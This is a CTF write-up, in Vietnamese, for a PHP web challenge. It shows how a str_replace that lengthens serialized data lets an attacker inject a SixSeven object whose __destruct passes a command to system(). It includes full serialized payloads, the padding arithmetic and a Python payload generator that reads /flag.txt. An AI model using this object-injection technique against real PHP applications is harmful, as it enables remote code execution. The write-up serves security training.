# Slopped Wishing Well

| Competition | WannaGame Freshman 2026 |
| ----------- | ----------------------- |
| Category    | Web Exploitation        |

## Prerequisite

- **PHP Insecure Deserialization**
- **Magic Methods**
- **Programming**

## Solution

Đọc codebase thì ta thấy có class `SixSeven` đáng chú ý:

```php
class SixSeven {
    public $data = null;

    public function __construct($data = null) {
        $this->data = $data;
    }

    public function __destruct() {
        if (
            is_array($this->data) &&
            isset($this->data['params'], $this->data['command']) &&
            $this->data['params'] === 'loveiswar'
        ) {
            system($this->data['command']);
        }
    }
}
```

Logic của `__destruct()` như sau: Nếu `$data` là một array, có tồn tại hai key `params` và `command`, đồng thời giá trị của `params` đúng bằng chuỗi `loveiswar`, chương trình sẽ gọi `system()` với giá trị nằm trong key `command`.

Như vậy, nếu tìm ra cách để kiểm soát giá trị `$data` của một object `SixSeven` trong chương trình thì ta có thể đạt được **Remote Code Execution (RCE)** thông qua magic method `__destruct()`.

### Insecure deserialize sink

Tuy trong source không có đoạn nào trực tiếp khởi tạo object `SixSeven` bằng dữ liệu do user kiểm soát, chương trình lại có một sink nguy hiểm ở luồng xử lý `POST`.

```php
class Wish {
    public $name;
    public $wish;

    public function __construct($name, $wish) {
        $this->name = $name;
        $this->wish = $wish;
    }
}

$output = null;
$error = null;

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $name = (string) ($_POST['name'] ?? '');
    $wish = (string) ($_POST['wish'] ?? '');

    if (strpos($name . $wish, 'S:') !== false) {
        $error = 'Unsupported serialization format.';
    } else {
        $wishData = serialize(new Wish($name, $wish));

        # I dont like devobass
        $wishData = str_replace('devobass', 'idontlikethis', $wishData);
        var_dump($wishData);

        try {
            $output = unserialize($wishData);
        } catch (Throwable $exception) {
            $error = $exception->getMessage();
        }

        if ($output === false) {
            $error = 'Who are you? :(';
        }
    }
}
?>
```

Khi người dùng submit form, hai tham số `name` và `wish` được lấy trực tiếp từ `$_POST` rồi ép về kiểu string:

```php
$name = (string) ($_POST['name'] ?? '');
$wish = (string) ($_POST['wish'] ?? '');
```

Sau đó server tạo ra biến `$wishData` bằng cách serialize object `Wish` được tạo ra từ giá trị của hai biến `$name` và `$wish`:

```php
$wishData = serialize(new Wish($name, $wish));
```

Nếu `$name = 'ducdev'` và `$wish = 'UIT.GoGlobal champion'` thì ta sẽ nhận được chuỗi serialize như sau:

```text
O:4:"Wish":2:{
  s:4:"name";s:6:"ducdev";
  s:4:"wish";s:21:"UIT.GoGlobal champion";
}
```

Đến đây thì logic code vẫn an toàn, nhưng vấn đề xảy ra ở dòng tiếp theo.

```php
$wishData = str_replace('devobass', 'idontlikethis', $wishData);
```

Hàm `str_replace` trả về chuỗi mới sau khi thay thế toàn bộ chuỗi `'devobass'` thành `'idontlikethis'`.

Ví dụ nếu người dùng nhập `$name = 'devobass'` và `$wish = 'hello'`, trước khi gọi `str_replace()`, chuỗi serialized sẽ là:

```text
O:4:"Wish":2:{s:4:"name";s:8:"devobass";s:4:"wish";s:5:"hello";}
```

Sau khi thay `devobass` thành `idontlikethis`, chuỗi trở thành:

```text
O:4:"Wish":2:{s:4:"name";s:8:"idontlikethis";s:4:"wish";s:5:"hello";}
```

Có thể thấy nội dung thật sự của property `name` đã đổi từ `devobass` thành `idontlikethis`, tức từ 8 bytes thành 13 bytes. Tuy nhiên phần metadata độ dài vẫn là `s:8`, vì `str_replace()` chỉ thay nội dung chuỗi thô chứ không cập nhật lại format serialized của PHP.

Sau đó, code thử deserialize `$wishData` và đưa kết quả vào biến `$output`.

```php
try {
    $output = unserialize($wishData);
} catch (Throwable $exception) {
    $error = $exception->getMessage();
}

if ($output === false) {
    $error = 'Who are you? :(';
}
```

Như vậy với ví dụ trên, `unserialize()` sẽ không parse được serialized string đã bị lệch format và `$output` sẽ có giá trị `false`.

Phân tích kỹ hơn, ta thấy `'idontlikethis'` dài hơn `'devobass'` đúng 5 bytes. Vậy, mỗi lần một chuỗi `devobass` được thay bằng `idontlikethis`, phần nội dung thực tế trong serialized string sẽ dài ra thêm 5 bytes, trong khi metadata độ dài vẫn giữ nguyên.

Nếu chỉ để chuỗi bị lệch một cách ngẫu nhiên thì `unserialize()` sẽ lỗi. Nhưng nếu ta kiểm soát được phần dữ liệu nằm sau điểm parser dừng, ta có thể sắp xếp phần đó thành serialized syntax hợp lệ.

Mục tiêu lúc này là làm cho parser đọc hết value của property `name` đúng tại vị trí ta muốn, rồi phần phía sau sẽ được parse tiếp như một property hợp lệ của object `Wish`.

Để dễ hình dung hơn, ta xét lại ví dụ bị lỗi ở trên:

```text
s:8:"idontlikethis";s:4:"wish";s:5:"hello";
     |--------|^
      8 bytes |
              parser mong đợi dấu " ở đây, nhưng gặp chữ e
```

Khi gặp `s:8`, parser chỉ đọc đúng 8 bytes đầu làm nội dung string, tức là `idontlik`. Sau đó parser mong đợi byte tiếp theo phải là dấu `"` để đóng string. Nhưng byte tiếp theo lại là chữ `e` trong phần còn lại của `idontlikethis`, nên serialized string bị sai format.

Vậy nếu ta muốn parser không lỗi, ta cần căn sao cho sau khi parser đọc đủ số byte đã khai báo, phần tiếp theo bắt đầu bằng `";`. Dấu `"` đóng string của property `name`, dấu `;` kết thúc value, còn phần phía sau sẽ được đọc tiếp như serialized data hợp lệ.

Nói cách khác, ta muốn serialized string sau khi bị lệch có dạng:

```text
s:<len>:"<phần parser đọc vào name>";<serialize_object_inject>
        |------------------------|^^
              đúng <len> bytes  ||
                                |dấu ; kết thúc value của name
                                dấu " đóng string của property name
```

Phần `<serialize_object_inject>` sẽ có dạng: `"wish": serialize object SixSeven`. Khi viết sang format serialized của PHP, ta có payload:

```text
s:4:"wish";O:8:"SixSeven":1:{s:4:"data";a:2:{s:6:"params";s:9:"loveiswar";s:7:"command";s:14:"echo '4uckd3v'";}}}
```

Nếu biểu diễn lại payload trên dưới dạng PHP object sau khi `unserialize()`:

```php
$output->wish = new SixSeven([
    "params" => "loveiswar",
    "command" => "echo '4uckd3v'",
]);
```

Tức là property `wish` của object `Wish` đang được set thành một object `SixSeven`. Trong object này, `$data` có `params = loveiswar` để thỏa điều kiện trong `__destruct()`, còn `command = echo '4uckd3v'` là lệnh sẽ được đưa vào `system()`.

### Calculate payload length

Bây giờ ta cần căn số lần lặp `devobass` sao cho sau khi replace, parser đọc vừa hết phần padding và dừng ngay trước payload. Payload phía sau phải bắt đầu bằng `";`: dấu `"` đóng string của property `name`, dấu `;` kết thúc value, rồi phần sau khai báo property `wish` chứa object `SixSeven`.

```text
";s:4:"wish";O:8:"SixSeven":1:{s:4:"data";a:2:{s:6:"params";s:9:"loveiswar";s:7:"command";s:13:"cat /flag.txt";}}}
```

Payload này dài 114 bytes. Mỗi lần `devobass` bị thay thành `idontlikethis`, serialized string dài ra thêm 5 bytes. Nói cách khác, nếu ta đặt `devobass` lặp `n` lần trước payload, ta sẽ tạo được độ lệch `5 * n` bytes.

Ta cần độ lệch này bằng đúng độ dài payload phía sau. Vì vậy độ dài payload phải là bội số của 5. 114 chưa chia hết cho 5, nên ta thêm 1 dấu cách ở cuối payload để thành 115 bytes; khi đó số lần lặp cần dùng là `115 / 5 = 23`.

```text
payload length = 115
repeat devobass = 23
name = "devobass" * 23 + payload
```

Trước `str_replace()`, PHP serialize property `name` với độ dài `23 * 8 + 115 = 299`:

```text
s:299:"[devobass x23][payload 115 bytes]";
```

Sau `str_replace()`, đoạn đầu phình thành `idontlikethis x23`, cũng đúng 299 bytes do `23 * 13 = 299`:

```text
s:299:"[idontlikethis x23][payload 115 bytes]";
```

Lúc này `unserialize()` đọc vừa hết `idontlikethis x23` làm giá trị của property `name`, rồi dừng đúng trước payload. Byte tiếp theo là `"` trong `";`, nên value của property `name` kết thúc hợp lệ và object `SixSeven` phía sau được parse tiếp.

Phần phía sau payload trong serialized string gốc vẫn còn, tuy nhiên payload của ta đã tự đóng xong object `Wish` nên phần còn lại chỉ bị xem là dữ liệu thừa sau object đã parse xong. PHP có thể warning nhưng `unserialize()` vẫn trả về object đã parse được.

### Payload Generator

```python
cmd = "cat /flag.txt"

payload = (
    '";s:4:"wish";O:8:"SixSeven":1:{'
    's:4:"data";a:2:{'
    's:6:"params";s:9:"loveiswar";'
    f's:7:"command";s:{len(cmd)}:"{cmd}";'
    '}}}'
)

while len(payload) % 5 != 0:
    payload += " "

name = "devobass" * (len(payload) // 5) + payload

print("name =", name)
```

### Flag:

```text
W1{hacked_by_devobass_ahrial_bi_lo_flag_sieu_oc_cho}
```
